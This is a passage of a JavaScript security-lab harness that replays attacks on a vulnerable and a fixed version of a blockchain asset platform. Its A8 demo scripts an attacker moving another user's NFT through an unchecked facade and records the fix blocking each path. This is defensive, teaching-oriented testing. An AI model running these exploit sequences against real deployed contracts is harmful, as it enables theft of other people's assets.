        source: "Architecture demo; review finding F9",
        vulnerable,
        fixed: {
          steps: clean([fMint]).concat([
            offchain("verifier", "GET /api/public/tokens/0 before tampering", before.status, before.body.metadataStatus === "verified", `metadataStatus = ${before.body.metadataStatus}`),
            offchain("verifier", "GET /api/public/tokens/0 after the stored file was edited", after.status, after.body.metadataStatus !== "tampered", `metadataStatus = ${after.body.metadataStatus}`)
          ]),
          attackSucceeded: after.body.metadataStatus !== "tampered",
          summary: "detected as tampered",
          result: `The public verifier hashed the served file and compared it with the contentHash minted on-chain: "${before.body.metadataStatus}" before, "${after.body.metadataStatus}" after the edit.`
        }
      };
    } finally {
      await be.close();
    }
  }

  // -----------------------------------------------------------------------------------
  // A8. Moving someone else's token through the facade (F3)
  // -----------------------------------------------------------------------------------
  async function a8FacadeTheft() {
    const { admin, manager, user, attacker } = await signers();

    const v0 = await deployV0(admin);
    for (const s of [manager, user, attacker]) await (await v0.did.connect(s).registerDID("0xk", "")).wait();
    await (await v0.core.connect(admin).assignRole(manager.address, Role.MANAGER)).wait();
    await (await v0.core.connect(manager).mintAndAllocateAsset(user.address, "Laptop", "", "ASSET", "ipfs://l")).wait();
    // The original tests made facade transfers work by giving PlatformCore a DID (via the
    // F2 bug, registerIdentity registers the *contract*) and the ADMIN role.
    const vSteps = [
      await step("anyone", "registerIdentity() on PlatformCore, which registers a DID for PlatformCore itself (F2)", v0.core, "registerIdentity", ["0xcore", ""], attacker),
      await step("admin", "assignRole(PlatformCore, ADMIN), the original test fixture's workaround", v0.rbac, "assignRole", [await v0.core.getAddress(), Role.ADMIN], admin),
      await step("attacker", "PlatformCore.transferAsset(victim's token, attacker)", v0.core, "transferAsset", [0, attacker.address], attacker)
    ];
    const vulnerable = {
      steps: clean(vSteps),
      attackSucceeded: (await v0.nft.ownerOf(0)) === attacker.address,
      summary: "anyone moves anyone's token",
      result: "With the configuration the original tests used, anyone could move anyone's token: PlatformCore never checked that the caller owns it."
    };

    const f = await deployFixed();
    for (const s of [manager, user, attacker]) await (await f.platformCore.connect(s).registerIdentity("0xk", "")).wait();
    await (await f.platformCore.connect(admin).assignRole(manager.address, Role.MANAGER)).wait();
    const a = prepareMetadata({ name: "Laptop", tokenType: "ASSET" });
    await (await f.platformCore.connect(manager).mintAsset(user.address, a.cid, a.contentHash)).wait();
    const fSteps = [
      await step("attacker", "requestTransfer(victim's token, attacker)", f.platformCore, "requestTransfer", [0, attacker.address], attacker),
      await step("attacker", "approveTransfer(victim's token) with no role", f.platformCore, "approveTransfer", [0], attacker),
      await step("attacker", "transferFrom on AssetNFT", f.assetNFT, "transferFrom", [user.address, attacker.address, 0], attacker)
    ];
    const fixed = {
      steps: clean(fSteps),
      attackSucceeded: (await f.assetNFT.ownerOf(0)) !== user.address,
      summary: "blocked",
      result: "Every path reverted: only the owner can request a transfer, only a Manager or the Admin can approve it, and ERC-721 transfers are closed."
    };
    return {
      id: "A8",
      title: "Moving someone else's token through the facade",
      stride: "Tampering, Elevation of privilege",
      source: "Review findings F2, F3, F16",
      vulnerable,
      fixed
    };
  }

  async function runAll() {
    const net = await provider.getNetwork();
    const demos = [];
    for (const fn of [a1UnauthorizedMint, a2AuditBypass, a3Reentrancy, a4SiweReplay, a5CompromisedManager, a6FrontRunRevocation, a7TamperedMetadata, a8FacadeTheft]) {
      demos.push(await fn());
    }
    return { network: hre.network.name, chainId: Number(net.chainId), ranAt: new Date().toISOString(), demos };
  }

  return { runAll, a1UnauthorizedMint, a2AuditBypass, a3Reentrancy, a4SiweReplay, a5CompromisedManager, a6FrontRunRevocation, a7TamperedMetadata, a8FacadeTheft };
}

module.exports = { createLab };
